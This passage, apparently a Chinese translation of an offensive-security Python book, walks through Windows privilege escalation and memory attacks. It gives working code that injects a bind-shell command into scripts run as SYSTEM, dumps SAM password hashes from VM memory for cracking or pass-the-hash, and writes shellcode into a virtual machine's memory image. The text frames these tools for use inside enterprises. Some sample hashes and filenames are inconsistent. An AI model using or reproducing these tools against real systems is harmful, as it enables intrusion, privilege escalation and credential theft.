20130907115227.048683-300,JUSTIN-V2TRL6LD\Administrator,C:\WINDOWS\system32\notepad.exe,"C:\WINDOWS\system32\notepad.exe" ,740,508,N/A

20130907115237.095300-300,JUSTIN-V2TRL6LD\Administrator,C:\WINDOWS\system32\calc.exe,"C:\WINDOWS\system32\calc.exe" ,2920,508,N/A
```

运行脚本后，我启动了 `notepad.exe` 和 `calc.exe`。你可以看到信息被正确输出，并注意到两个进程的父进程 ID 都设置为 508，这是我虚拟机中 `explorer.exe` 的进程 ID。现在你可以稍作休息，让这个脚本运行一天，观察所有进程、计划任务和各种软件更新程序的运行情况。如果你（不）走运的话，甚至可能发现恶意软件。注销并重新登录目标系统也很有用，因为这些操作生成的事件可能指示特权进程。既然我们已经有了基本的进程监控，现在让我们完善日志中的权限字段，并了解一下 Windows 权限的工作原理及其重要性。

### Windows 令牌权限

根据微软的定义，Windows 令牌是“描述进程或线程安全上下文的对象。”³ 令牌的初始化方式以及设置在令牌上的权限和特权，决定了该进程或线程可以执行哪些任务。一个善意的开发者可能有一个作为安全产品一部分的系统托盘应用程序，他们希望赋予非特权用户控制主 Windows 服务（一个驱动程序）的能力。开发者在进程上使用原生 Windows API 函数 `AdjustTokenPrivileges`，并天真地授予系统托盘应用程序 `SeLoadDriver` 权限。开发者没有考虑到的是，如果你能进入那个系统托盘应用程序，你现在也拥有了加载或卸载任何你想要的驱动程序的能力，这意味着你可以植入一个内核模式 rootkit——而这意味着游戏结束。

请记住，如果你无法以 SYSTEM 或管理员用户身份运行你的进程监控器，那么你需要留意你*能够*监控哪些进程，并查看是否有任何可以利用的额外权限。一个以你的用户身份运行但权限错误的进程，是获取 SYSTEM 权限或在内核中运行代码的绝佳途径。我总是关注的有趣权限列在表 10-1 中。它并不详尽，但可以作为一个很好的起点。⁴

**表 10-1：有趣的权限**

| 权限名称 | 授予的访问权限 |
| :--- | :--- |
| SeBackupPrivilege | 这使用户进程能够备份文件和目录，并且无论其 ACL 如何定义，都授予对文件的读取访问权限。 |
| SeDebugPrivilege | 这使用户进程能够调试其他进程。这还包括获取进程句柄以将 DLL 或代码注入到正在运行的进程中。 |
| SeLoadDriver | 这使用户进程能够加载或卸载驱动程序。 |

现在我们已经了解了权限的基础知识以及要寻找哪些权限，让我们利用 Python 自动检索我们正在监控的进程上已启用的权限。我们将使用 `win32security`、`win32api` 和 `win32con` 模块。如果你遇到无法加载这些模块的情况，所有以下函数都可以使用 `ctypes` 库转换为原生调用；只是工作量更大。将以下代码直接添加到 *process_monitor.py* 中现有的 `log_to_file` 函数上方：

```
def get_process_privileges(pid):
    try:
        # obtain a handle to the target process
        hproc = win32api.OpenProcess(win32con.PROCESS_QUERY_INFORMATION, False, pid)

        # open the main process token
        htok = win32security.OpenProcessToken(hproc, win32con.TOKEN_QUERY)

        # retrieve the list of privileges enabled
        privs = win32security.GetTokenInformation(htok, win32security.TokenPrivileges)

        # iterate over privileges and output the ones that are enabled
        priv_list = ""
        for i in privs:
            # check if the privilege is enabled
            if i[1] == 3:
                priv_list += "%s|" % win32security.LookupPrivilegeName(None,i[0])
    except:
        priv_list = "N/A"

    return priv_list
```

我们使用进程 ID 来获取目标进程的句柄 ❶。接下来，我们打开进程令牌 ❷，然后请求该进程的令牌信息 ❸。通过发送 `win32security.TokenPrivileges` 结构，我们指示 API 调用返回该进程的所有权限信息。函数调用返回一个元组列表，其中元组的第一个成员是权限，第二个成员描述该权限是否已启用。因为我们只关心已启用的权限，所以我们首先检查启用位 ❹，然后查找该权限的人类可读名称 ❺。

接下来，我们将修改现有代码，以便正确输出和记录此信息。将以下代码行从：

```
privileges = "N/A"
```

改为：

```
privileges = get_process_privileges(pid)
```

现在我们已经添加了权限跟踪代码，让我们重新运行 *process_monitor.py* 脚本并检查输出。你应该会看到如下输出所示的权限信息：

```
C:\> python.exe process_monitor.py
20130907233506.055054-300,JUSTIN-V2TRL6LD\Administrator,C:\WINDOWS\system32\notepad.exe,"C:\WINDOWS\system32\notepad.exe" ,660,508,SeChangeNotifyPrivilege|SeImpersonatePrivilege|SeCreateGlobalPrivilege|

20130907233515.914176-300,JUSTIN-V2TRL6LD\Administrator,C:\WINDOWS\system32\calc.exe,"C:\WINDOWS\system32\calc.exe" ,1004,508,SeChangeNotifyPrivilege|SeImpersonatePrivilege|SeCreateGlobalPrivilege|
```

你可以看到我们正确地记录了这些进程的已启用权限。我们可以轻松地在脚本中加入一些智能逻辑，只记录以非特权用户身份运行但启用了有趣权限的进程。我们将看到，这种进程监控的使用将如何帮助我们找到不安全地使用外部文件的进程。

### 赢得竞争

批处理脚本、VBScript 和 PowerShell 脚本通过自动化单调的任务，使系统管理员的工作更轻松。它们的目的各不相同，从持续向中央清单服务注册到强制从其自己的存储库更新软件。一个常见问题是这些脚本文件缺乏适当的 ACL。在许多情况下，在原本安全的服务器上，我发现批处理脚本或 PowerShell 脚本每天由 SYSTEM 用户运行一次，但同时可被任何用户全局写入。

如果你在企业环境中运行你的进程监控器足够长的时间（或者你只是安装了本章开头提供的示例服务），你可能会看到类似这样的进程记录：

```
20130907233515.914176-300,NT AUTHORITY\SYSTEM,C:\WINDOWS\system32\cscript.exe, C:\WINDOWS\system32\cscript.exe /nologo "C:\WINDOWS\Temp\znd1dsddfggg.vbs",1004,4,SeChangeNotifyPrivilege|SeImpersonatePrivilege|SeCreateGlobalPrivilege|
```

你可以看到一个 SYSTEM 进程生成了 *cscript.exe* 二进制文件，并传入了 *C:\WINDOWS\Temp\and1dsddfggg.vbs* 参数。提供的示例服务应该每分钟生成一次这些事件。如果你列出目录，你将不会看到这个文件存在。发生的情况是，该服务创建一个随机文件名，将 VBScript 写入文件，然后执行该 VBScript。我在许多情况下看到商业软件执行此操作，也看到过软件将文件复制到临时位置、执行然后删除这些文件的情况。

为了利用这种情况，我们必须有效地与执行代码进行一场竞争。当软件或计划任务创建文件时，我们需要能够在进程执行它并最终删除它之前，将自己的代码注入到文件中。诀窍在于一个方便的 Windows API，名为 *ReadDirectoryChangesW*，它使我们能够监视目录中文件或子目录的任何更改。我们还可以过滤这些事件，以便能够确定文件何时被“保存”，从而在执行之前快速注入我们的代码。简单地监视所有临时目录 24 小时或更长时间可能非常有用，因为有时你会发现有趣的漏洞或信息泄露，以及潜在的权限提升。

让我们从创建一个文件监视器开始，然后在此基础上构建自动注入代码的功能。创建一个名为 *file_monitor.py* 的新文件，并敲入以下内容：

```
# Modified example that is originally given here:
# http://timgolden.me.uk/python/win32_how_do_i/watch_directory_for_changes.html
import tempfile
import threading
import win32file
import win32con
import os
```

---
**脚注：**
² Win32_Process 类文档：http://msdn.microsoft.com/en-us/library/aa394372(v=vs.85).aspx
³ MSDN – 访问令牌：http://msdn.microsoft.com/en-us/library/Aa374909.aspx
⁴ 有关完整权限列表，请访问 http://msdn.microsoft.com/en-us/library/windows/desktop/bb530716(v=vs.85).aspx。

### 这些是常见的临时文件目录
dirs_to_monitor = ["C:\WINDOWS\Temp",tempfile.gettempdir()]

# 文件修改常量
FILE_CREATED      = 1
FILE_DELETED      = 2
FILE_MODIFIED     = 3
FILE_RENAMED_FROM = 4
FILE_RENAMED_TO   = 5

def start_monitor(path_to_watch):

    # 我们为每次监控运行创建一个线程
    FILE_LIST_DIRECTORY = 0x0001

    h_directory = win32file.CreateFile(
        path_to_watch,
        FILE_LIST_DIRECTORY,
        win32con.FILE_SHARE_READ | win32con.FILE_SHARE_WRITE | win32con.FILE_SHARE_DELETE,
        None,
        win32con.OPEN_EXISTING,
        win32con.FILE_FLAG_BACKUP_SEMANTICS,
        None)

    while 1:
        try:
            results = win32file.ReadDirectoryChangesW(
                h_directory,
                1024,
                True,
                win32con.FILE_NOTIFY_CHANGE_FILE_NAME |
                win32con.FILE_NOTIFY_CHANGE_DIR_NAME |
                win32con.FILE_NOTIFY_CHANGE_ATTRIBUTES |
                win32con.FILE_NOTIFY_CHANGE_SIZE |
                win32con.FILE_NOTIFY_CHANGE_LAST_WRITE |
                win32con.FILE_NOTIFY_CHANGE_SECURITY,
                None,
                None
                )

            for action,file_name in results:
                full_filename = os.path.join(path_to_watch, file_name)

                if action == FILE_CREATED:
                    print "[ + ] Created %s" % full_filename
                elif action == FILE_DELETED:
                    print "[ - ] Deleted %s" % full_filename
                elif action == FILE_MODIFIED:
                    print "[ * ] Modified %s" % full_filename

                    # 转储文件内容
                    print "[vvv] Dumping contents..."
                    try:
                        fd = open(full_filename,"rb")
                        contents = fd.read()
                        fd.close()
                        print contents
                        print "[^^^] Dump complete."
                    except:
                        print "[!!!] Failed."

                elif action == FILE_RENAMED_FROM:
                    print "[ > ] Renamed from: %s" % full_filename
                elif action == FILE_RENAMED_TO:
                    print "[ < ] Renamed to: %s" % full_filename
                else:
                    print "[???] Unknown: %s" % full_filename
        except:
            pass

for path in dirs_to_monitor:
    monitor_thread = threading.Thread(target=start_monitor,args=(path,))
    print "Spawning monitoring thread for path: %s" % path
    monitor_thread.start()

我们定义了一个希望监控的目录列表❶，在我们的例子中是两个常见的临时文件目录。请记住，可能还有其他你想要关注的地方，因此可以根据需要编辑此列表。对于这些路径中的每一个，我们都将创建一个监控线程，该线程调用`start_monitor`函数。此函数的第一个任务是获取我们希望监控的目录的句柄❷。然后我们调用`ReadDirectoryChangesW`函数❸，该函数会在发生更改时通知我们。我们接收到发生更改的目标文件的文件名以及发生的事件类型❹。由此，我们打印出关于该特定文件发生情况的有用信息，如果我们检测到文件已被修改，我们会转储文件内容以供参考❺。

### 动手试试

打开一个`cmd.exe` shell并运行`file_monitor.py`：

```
C:\> python.exe file_monitor.py
```

打开第二个`cmd.exe` shell并执行以下命令：

```
C:\> cd %temp%
C:\DOCUME~1\ADMINI~1\LOCALS~1\Temp> echo hello > filetest
C:\DOCUME~1\ADMINI~1\LOCALS~1\Temp> rename filetest file2test
C:\DOCUME~1\ADMINI~1\LOCALS~1\Temp> del file2test
```

你应该会看到类似以下的输出：

```
Spawning monitoring thread for path: C:\WINDOWS\Temp
Spawning monitoring thread for path: c:\docume~1\admini~1\locals~1\temp
[ + ] Created c:\docume~1\admini~1\locals~1\temp\filetest
[ * ] Modified c:\docume~1\admini~1\locals~1\temp\filetest
[vvv] Dumping contents...
hello

[^^^] Dump complete.
[ > ] Renamed from: c:\docume~1\admini~1\locals~1\temp\filetest
[ < ] Renamed to: c:\docume~1\admini~1\locals~1\temp\file2test
[ * ] Modified c:\docume~1\admini~1\locals~1\temp\file2test
[vvv] Dumping contents...
hello

[^^^] Dump complete.
[ - ] Deleted c:\docume~1\admini~1\locals~1\temp\FILE2T~1
```

如果以上所有操作都按计划进行，我建议你在目标系统上让文件监控器运行24小时。你可能会惊讶（也可能不会）地看到文件被创建、执行和删除。你也可以使用你的进程监控脚本来尝试查找有趣的文件路径进行监控。软件更新可能特别值得关注。让我们继续，添加自动将代码注入目标文件的能力。

### 代码注入

既然我们可以监控进程和文件位置，让我们来看看如何自动将代码注入目标文件。我见过的最常用的脚本语言是VBScript、批处理文件和PowerShell。我们将创建非常简单的代码片段，这些片段会以原始服务的权限级别生成我们*bhpnet.py*工具的编译版本。使用这些脚本语言可以做大量恶意的事情；⁵我们将创建一个通用框架来实现这一点，然后你可以自由发挥。让我们修改我们的*file_monitor.py*脚本，并在文件修改常量之后添加以下代码：

```
file_types = {}

command = "C:\WINDOWS\TEMP\bhpnet.exe -l -p 9999 -c"
file_types['.vbs'] = ["\r\nbhpmarker\r\n", "\r\nCreateObject("Wscript.Shell").Run("%s")\r\n" % command]

file_types['.bat'] = ["\r\nREM bhpmarker\r\n", "\r\n%s\r\n" % command]

file_types['.ps1'] = ["\r\n#bhpmarker", "Start-Process "%s"\r\n" % command]
```

5. Carlos Perez在PowerShell方面做了一些了不起的工作；参见 http://www.darkoperator.com/。

```
# 处理代码注入的函数
def inject_code(full_filename,extension,contents):

    # 我们的标记是否已经在文件中？
    if file_types[extension][0] in contents:
        return

    # 没有标记；让我们注入标记和代码
    full_contents  = file_types[extension][0]
    full_contents += file_types[extension][1]
    full_contents += contents

    fd = open(full_filename,"wb")
    fd.write(full_contents)
    fd.close()

    print "[\o/] Injected code."

    return
```

我们首先定义一个代码片段字典，这些片段与特定的文件扩展名①匹配，其中包含一个唯一标记和我们想要注入的代码。我们使用标记的原因是为了避免陷入无限循环：我们看到文件修改，插入我们的代码（这会导致后续的文件修改事件），如此循环往复。这会持续到文件变得巨大，硬盘开始哀嚎。下一段代码是我们的`inject_code`函数，它处理实际的代码注入和文件标记检查。在我们验证标记不存在②之后，我们写出标记和我们希望目标进程运行的代码③。现在我们需要修改我们的主事件循环，以包含文件扩展名检查和对`inject_code`的调用。

```
--snip--
        elif action == FILE_MODIFIED:
            print "[ * ] Modified %s" % full_filename

            # 转储文件内容
            print "[vvv] Dumping contents..."

            try:
                fd = open(full_filename,"rb")
                contents = fd.read()
                fd.close()
                print contents
                print "[^^^] Dump complete."
            except:
                print "[!!!] Failed."

            filename,extension = os.path.splitext(full_filename)
            if extension in file_types:
                inject_code(full_filename,extension,contents)
--snip--
```

这是对我们主循环的一个相当直接的补充。我们快速分割出文件扩展名①，然后将其与我们已知文件类型的字典②进行检查。如果在我们的字典中检测到该文件扩展名，我们就调用`inject_code`函数。让我们来试试看。

### 动手试试

如果你在本章开头安装了示例漏洞服务，你可以轻松测试你这个花哨的新代码注入器。确保服务正在运行，然后只需执行你的`file_monitor.py`脚本。最终，你应该会看到输出表明已创建并修改了一个.vbs文件，并且代码已被注入。如果一切顺利，你应该能够运行第2章的`bhpnet.py`脚本来连接你刚刚生成的监听器。为了确保你的权限提升有效，连接到监听器并检查你正在以哪个用户身份运行。

```
justin$ ./bhpnet.py -t 192.168.1.10 -p 9999
<CTRL-D>
<BHP:#> whoami
NT AUTHORITY\SYSTEM
<BHP:#>
```

这将表明你已经获得了神圣的SYSTEM账户，并且你的代码注入成功了。
你可能读到本章结尾时，觉得其中一些攻击有点深奥。但你在大型企业内部待的时间越长，你就越会意识到这些攻击是相当可行的。本章中的工具都可以轻松扩展，或者变成一次性的专用脚本，你可以在特定情况下使用它们来入侵本地账户或应用程序。仅WMI本身就可以成为优秀的本地侦察数据源，一旦你进入网络，就可以利用它来推进攻击。权限提升是任何优秀木马的关键组成部分。

# 11

## 自动化攻击性取证

取证人员通常在发生安全事件后被召集，或用于确定是否发生了“事件”。他们通常需要获取受影响机器的内存快照，以捕获仅存在于内存中的加密密钥或其他信息。幸运的是，一个才华横溢的开发团队创建了一个名为 *Volatility* 的完整 Python 框架来完成此任务，它被宣传为一个高级内存取证框架。事件响应人员、取证检查员和恶意软件分析师也可以将 Volatility 用于各种其他任务，包括检查内核对象、检查和转储进程等。当然，我们更感兴趣的是 Volatility 提供的攻击性功能。

我们首先探索使用一些命令行功能从运行中的 VMWare 虚拟机中检索密码哈希，然后展示如何通过将 Volatility 包含在我们的脚本中来自动化这个两步过程。最后一个示例展示了如何将 shellcode 直接注入到运行中的虚拟机中我们选择的精确位置。这种技术对于对付那些偏执的用户非常有用，他们只在虚拟机中浏览或发送电子邮件。我们还可以在虚拟机快照中隐藏一个后门，当管理员恢复虚拟机时该后门将被执行。这种代码注入方法对于在具有 FireWire 端口的计算机上运行代码也很有用，你可以访问该端口，但计算机已锁定或处于休眠状态且需要密码。让我们开始吧！

### 安装

Volatility 极其易于安装；你只需从 https://code.google.com/p/volatility/downloads/list 下载它。我通常不进行完整安装。相反，我将其保存在本地目录中，并将该目录添加到我的工作路径中，正如你将在以下部分中看到的那样。还包含一个 Windows 安装程序。选择你选择的安装方法；无论你怎么做，它都应该可以正常工作。

### 配置文件

Volatility 使用 *配置文件* 的概念来确定如何应用必要的签名和偏移量，以便从内存转储中提取信息。但是，如果你可以通过 FireWire 或远程从目标获取内存映像，你可能不一定知道你正在攻击的操作系统的具体版本。值得庆幸的是，Volatility 包含一个名为 `imageinfo` 的插件，它会尝试确定你应该使用哪个配置文件来针对目标。你可以像这样运行插件：

```
$ python vol.py imageinfo -f "memorydump.img"
```

运行后，你应该会得到大量信息。最重要的一行是 Suggested Profiles 行，它应该看起来像这样：

```
Suggested Profile(s) : WinXPSP2x86, WinXPSP3x86
```

当你在目标上执行接下来的几个练习时，你应该将命令行标志 --profile 设置为显示的适当值，从列出的第一个开始。在上述场景中，我们将使用：

```
$ python vol.py plugin --profile="WinXPSP2x86" arguments
```

如果你设置了错误的配置文件，你会知道，因为所有插件都无法正常工作，或者 Volatility 会抛出错误，表明它找不到合适的地址映射。

### 获取密码哈希

在渗透后恢复 Windows 机器上的密码哈希是攻击者的常见目标。这些哈希可以离线破解以尝试恢复目标的密码，或者可以用于哈希传递攻击以访问其他网络资源。查看目标上的虚拟机或快照是尝试恢复这些哈希的绝佳场所。

无论目标是只在虚拟机中执行高风险操作的偏执用户，还是试图将其部分用户活动限制在虚拟机中的企业，在获得主机硬件访问权限后，虚拟机都是收集信息的绝佳切入点。

Volatility 使这个恢复过程变得极其简单。首先，我们将看看如何操作必要的插件来检索内存中可以检索密码哈希的偏移量，然后检索哈希本身。然后我们将创建一个脚本将此合并为一个步骤。

Windows 以哈希格式将本地密码存储在 SAM 注册表配置单元中，同时 Windows 启动密钥存储在系统注册表配置单元中。我们需要这两个配置单元才能从内存映像中提取哈希。首先，让我们运行 hivelist 插件，让 Volatility 提取这两个配置单元在内存中的偏移量。然后我们将此信息传递给 hashdump 插件以进行实际的哈希提取。进入你的终端并执行以下命令：

```
$ python vol.py hivelist --profile=WinXPSP2x86 -f "WindowsXPSP2.vmem"
```

一两分钟后，你应该会看到一些输出，显示这些注册表配置单元在内存中的位置。为了简洁起见，我剪掉了部分输出。

```
Virtual    Physical    Name
---------- ---------- ----
0xe1666b60 0x0ff01b60 \Device\HarddiskVolume1\WINDOWS\system32\config\software
0xe1673b60 0x0fedbb60 \Device\HarddiskVolume1\WINDOWS\system32\config\SAM
0xe1455758 0x070f7758 [no name]
0xe1035b60 0x06cd3b60 \Device\HarddiskVolume1\WINDOWS\system32\config\system
```

在输出中，你可以看到 SAM 和系统密钥的虚拟和物理内存偏移量以粗体显示。请记住，虚拟偏移量处理的是这些配置单元相对于操作系统在内存中的位置。物理偏移量是这些配置单元在磁盘上实际 .vmem 文件中的位置。现在我们有了 SAM 和系统配置单元，我们可以将虚拟偏移量传递给 hashdump 插件。回到你的终端并输入以下命令，注意你的虚拟地址将与我显示的不同。

```
$ python vol.py hashdump -d -d -f "WindowsXPSP2.vmem" --profile=WinXPSP2x86 -y 0xe1035b60 -s 0xe17adb60
```

运行上述命令应该会给你类似下面的结果：

```
Administrator:500:74f77d7aaaddd538d5b79ae2610dd89d4c:537d8e4d99dfbf5f5e92e1fa377041b27:::
Guest:501:aad3b435b51404ad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
HelpAssistant:1000:bf57b0cf30812c924dkkd68c99f0778f7:457fbd0ce4f6030978d124j272fa653:::
SUPPORT_38894df:1002:aad3b435221404eeaad3b435b51404ee:929d92d3fc02dcd099fdaecfdfa81aee:::
```

完美！我们现在可以将哈希发送给我们最喜欢的破解工具，或者执行哈希传递以通过其他服务的身份验证。

现在让我们将这个两步过程简化为我们自己的独立脚本。打开 *grabhashes.py* 并输入以下代码：

```
import sys
import struct
import volatility.conf as conf
import volatility.registry as registry

memory_file = "WindowsXPSP2.vmem"
sys.path.append("/Users/justin/Downloads/volatility-2.3.1")

registry.PluginImporter()
config = conf.ConfObject()

import volatility.commands as commands
import volatility.addrspace as addrspace

config.parse_options()
config.PROFILE = "WinXPSP2x86"
config.LOCATION = "file://%s" % memory_file

registry.register_global_options(config, commands.Command)
registry.register_global_options(config, addrspace.BaseAddressSpace)
```

首先，我们设置一个变量指向我们要分析的内存映像 ①。接下来，我们包含我们的 Volatility 下载路径 ②，以便我们的代码可以成功导入 Volatility 库。其余的辅助代码只是为了设置我们的 Volatility 实例，并设置配置文件和配置选项。

现在让我们插入我们实际的哈希转储代码。将以下行添加到 *grabhashes.py*。

```
from volatility.plugins.registry.registryapi import RegistryApi
from volatility.plugins.registry.lsadump import HashDump

registry = RegistryApi(config)
registry.populate_offsets()
```

```
sam_offset = None
sys_offset = None

for offset in registry.all_offsets:

    if registry.all_offsets[offset].endswith("\SAM"):
        sam_offset = offset
        print "[*] SAM: 0x%08x" % offset

    if registry.all_offsets[offset].endswith("\system"):
        sys_offset = offset
        print "[*] System: 0x%08x" % offset

    if sam_offset is not None and sys_offset is not None:
        config.sys_offset = sys_offset
        config.sam_offset = sam_offset

    hashdump = HashDump(config)

    for hash in hashdump.calculate():
        print hash

    break

if sam_offset is None or sys_offset is None:
    print "[*] Failed to find the system or SAM offsets."
```

我们首先实例化一个新的 RegistryApi 实例 ❶，这是一个包含常用注册表函数的辅助类；它只接受当前配置作为参数。然后 populate_offsets ❷ 调用执行等同于我们之前介绍的运行 hivelist 命令的操作。接下来，我们开始遍历每个发现的配置单元，寻找 SAM ❸ 和系统 ❹ 配置单元。当它们被发现时，我们用它们各自的偏移量 ❺ 更新当前配置对象。然后我们创建一个 HashDump 对象 ❻ 并传入当前配置对象。最后一步 ❼ 是遍历 calculate 函数调用的结果，该函数调用产生实际的用户名及其关联的哈希。

现在将此脚本作为独立的 Python 文件运行：

```
$ python grabhashes.py
```

你应该会看到与独立运行两个插件时相同的输出。我建议的一个技巧是，当你希望将功能链接在一起（或借用现有功能）时，通过 grep 查看 Volatility 源代码，看看他们是如何在底层实现的。Volatility 不像 Scapy 那样是一个 Python 库，但通过检查开发人员如何使用他们的代码，你将看到如何正确使用他们公开的任何类或函数。

现在让我们继续进行一些简单的逆向工程，以及有针对性的代码注入以感染虚拟机。

### 直接代码注入

随着时间的推移，虚拟化技术的使用越来越频繁，无论是出于偏执的用户、办公软件的跨平台需求，还是服务集中到更强大的硬件系统。在每种情况下，如果你已经入侵了一个主机系统并发现正在使用虚拟机，那么潜入其中会非常方便。如果你还发现虚拟机快照文件散落在各处，它们可以成为植入shellcode以实现持久化的完美位置。如果用户恢复到你已感染的快照，你的shellcode将会执行，你将获得一个全新的shell。

执行对客户机的代码注入部分在于，我们需要找到一个理想的位置来注入代码。如果你有时间，一个完美的地方是在SYSTEM进程中找到主服务循环，因为你可以保证在虚拟机上拥有高权限，并且你的shellcode会被调用。缺点是，如果你选错了位置，或者你的shellcode编写不当，你可能会损坏进程并被最终用户发现，或者导致虚拟机本身崩溃。

我们将以Windows计算器应用程序作为起始目标进行一些简单的逆向工程。第一步是在Immunity Debugger¹中加载*calc.exe*，并编写一个简单的代码覆盖脚本，帮助我们找到等号按钮的功能。其思想是我们可以快速执行逆向工程，测试我们的代码注入方法，并轻松重现结果。以此为基础，你可以继续寻找更棘手的目标并注入更高级的shellcode。然后，当然，找一台支持FireWire的计算机并在那里尝试！

让我们从一个简单的Immunity Debugger PyCommand开始。在你的Windows XP虚拟机上打开一个新文件，命名为*codecoverage.py*。确保将文件保存在Immunity Debugger主安装目录下的*PyCommands*文件夹中。

```python
from immlib import *

class cc_hook(LogBpHook):

    def __init__(self):

        LogBpHook.__init__(self)
        self.imm = Debugger()

    def run(self,regs):

        self.imm.log("%08x" % regs['EIP'],regs['EIP'])
        self.imm.deleteBreakpoint(regs['EIP'])

        return
```

1. 在此下载Immunity Debugger：http://debugger.immunityinc.com/.

```python
def main(args):

    imm = Debugger()

    calc = imm.getModule("calc.exe")
    imm.analyseCode(calc.getCodebase())

    functions = imm.getAllFunctions(calc.getCodebase())

    hooker = cc_hook()

    for function in functions:
        hooker.add("%08x" % function, function)

    return "Tracking %d functions." % len(functions)
```

这是一个简单的脚本，它找到*calc.exe*中的每个函数，并为每个函数设置一个一次性断点。这意味着对于每个被执行的函数，Immunity Debugger会输出该函数的地址，然后移除断点，这样我们就不会持续记录相同的函数地址。在Immunity Debugger中加载*calc.exe*，但先不要运行它。然后在Immunity Debugger屏幕底部的命令栏中输入：

```
!codecoverage
```

现在你可以按F9键运行该进程。如果你切换到日志视图（ALT-L），你会看到函数在滚动。现在点击你想要的任何按钮，*除了*等号按钮。其思想是你想执行除你正在寻找的那个函数之外的所有函数。在你点击足够多之后，在日志视图中右键单击并选择**Clear Window**。这将移除你之前点击过的所有函数。你可以通过点击之前点击过的按钮来验证这一点；你不应该在日志窗口中看到任何内容出现。现在让我们点击那个讨厌的等号按钮。你应该只在日志屏幕中看到一个条目（你可能需要输入一个表达式，如3+3，然后按等号按钮）。在我的Windows XP SP2虚拟机上，这个地址是0x01005D51。

好了！我们对Immunity Debugger和一些基本代码覆盖技术的快速之旅结束了，我们已经得到了想要注入代码的地址。让我们开始编写我们的Volatility代码来执行这个棘手的任务。

这是一个多阶段的过程。我们首先需要扫描内存以查找*calc.exe*进程，然后在其内存空间中搜索注入shellcode的位置，以及在RAM镜像中找到包含我们之前找到的函数的物理偏移量。然后，我们必须在等号按钮的函数地址处插入一个小跳转，跳转到我们的shellcode并执行它。本示例中使用的shellcode来自我在一个名为Countermeasure的精彩加拿大安全会议上所做的演示。这个shellcode使用硬编码的偏移量，因此你的结果可能有所不同。²

> 2. 如果你想编写自己的MessageBox shellcode，请参阅本教程：https://www.corelan.be/index.php/2010/02/25/exploit-writing-tutorial-part-9-introduction-to-win32-shellcoding/.

打开一个新文件，命名为*code_inject.py*，并敲出以下代码。

```python
import sys
import struct

equals_button = 0x01005D51

memory_file      = "WinXPSP2.vmem"
slack_space      = None
trampoline_offset = None

# read in our shellcode
❶ sc_fd = open("cmeasure.bin","rb")
sc     = sc_fd.read()
sc_fd.close()

sys.path.append("/Users/justin/Downloads/volatility-2.3.1")

import volatility.conf as conf
import volatility.registry as registry

registry.PluginImporter()
config = conf.ConfObject()

import volatility.commands as commands
import volatility.addrspace as addrspace

registry.register_global_options(config, commands.Command)
registry.register_global_options(config, addrspace.BaseAddressSpace)

config.parse_options()
config.PROFILE  = "WinXPSP2x86"
config.LOCATION = "file://%s" % memory_file
```

这个设置代码与你之前编写的代码相同，除了我们正在读取将要注入虚拟机的shellcode ❶。

现在让我们放置其余的代码以实际执行注入。

```python
import volatility.plugins.taskmods as taskmods

❶ p = taskmods.PSList(config)

❷ for process in p.calculate():

    if str(process.ImageFileName) == "calc.exe":

        print "[*] Found calc.exe with PID %d" % process.UniqueProcessId
        print "[*] Hunting for physical offsets...please wait."

        address_space = process.get_process_address_space()
        pages = address_space.get_available_pages()
```

我们首先实例化一个新的PSList类❶并传入我们当前的配置。PSList模块负责遍历内存镜像中检测到的所有正在运行的进程。我们遍历每个进程❷，如果我们发现一个calc.exe进程，我们获取其完整的地址空间❸和该进程的所有内存页❹。

现在我们将遍历内存页，以找到一块与我们的shellcode大小相同且填充为零的内存。同时，我们正在寻找等号按钮处理程序的虚拟地址，以便我们可以编写我们的跳板代码。输入以下代码，注意缩进。

```python
        for page in pages:
            physical = address_space.vtop(page[0])
            if physical is not None:
                if slack_space is None:
                    fd = open(memory_file, "r+")
                    fd.seek(physical)
                    buf = fd.read(page[1])
                    try:
                        offset = buf.index("\x00" * len(sc))
                        slack_space = page[0] + offset
                        print "[*] Found good shellcode location!"
                        print "[*] Virtual address: 0x%08x" % slack_space
                        print "[*] Physical address: 0x%08x" % (physical + offset)
                        print "[*] Injecting shellcode."
                        fd.seek(physical + offset)
                        fd.write(sc)
                        fd.flush()
                        # create our trampoline
                        tramp = "\xbb%s" % struct.pack("<L", page[0] + offset)
                        tramp += "\xff\xe3"
                        if trampoline_offset is not None:
                            break
                    except:
                        pass
                    fd.close()

            # check for our target code location
            if page[0] <= equals_button and \
                    equals_button < ((page[0] + page[1])-7):

                print "[*] Found our trampoline target at: 0x%08x" \
                    % (physical)

                # calculate virtual offset
                v_offset = equals_button - page[0]

                # now calculate physical offset
                trampoline_offset = physical + v_offset

                print "[*] Found our trampoline target at: 0x%08x" \
                    % (trampoline_offset)

                if slack_space is not None:
                    break

print "[*] Writing trampoline..."

fd = open(memory_file, "r+")
fd.seek(trampoline_offset)
fd.write(tramp)
fd.close()

print "[*] Done injecting code."
```

好了！让我们逐步了解所有这些代码的作用。当我们遍历每个页面时，代码返回一个包含两个成员的列表，其中page[0]是页面的地址，page[1]是页面的大小（以字节为单位）。当我们遍历内存的每个页面时，我们首先找到该页面所在位置的物理偏移量（记住磁盘上RAM镜像中的偏移量）❶。然后我们打开RAM镜像❷，定位到页面所在的偏移量，然后读取整个内存页面。然后我们尝试找到一个与我们的shellcode大小相同的NULL字节块❸；这就是我们将shellcode写入RAM镜像的位置❹。在找到合适的位置并注入shellcode之后，我们获取shellcode的地址并创建一小段x86操作码❺。这些操作码产生以下汇编代码：

```assembly
mov ebx, ADDRESS_OF_SHELLCODE
jmp ebx
```

请记住，你可以使用Volatility的反汇编功能来确保你反汇编了跳转所需的确切字节数，并在你的shellcode中恢复这些字节。我将此作为家庭作业留给你。

我们代码的最后一步是测试等号按钮功能是否存在于我们正在遍历的当前页面中⑥。如果找到，我们计算偏移量⑦，然后写出我们的跳板代码⑧。现在我们已经将跳板代码就位，它应该会将执行转移到我们放置在RAM镜像中的shellcode。

### 实际测试

第一步是关闭仍在运行的Immunity Debugger，并关闭所有 *calc.exe* 实例。现在启动 *calc.exe* 并运行你的代码注入脚本。你应该会看到如下输出：

```
$ python code_inject.py
[*] Found calc.exe with PID 1936
[*] Hunting for physical offsets...please wait.
[*] Found good shellcode location!
[*] Virtual address: 0x00010817
[*] Physical address: 0x33155817
[*] Injecting shellcode.
[*] Found our trampoline target at: 0x3abccd51
[*] Writing trampoline...
[*] Done injecting code.
```

太棒了！输出应该显示它找到了所有偏移量，并注入了shellcode。要测试它，只需进入你的虚拟机，快速做一个3+3的计算并按下等号按钮。你应该会看到一个消息弹出！

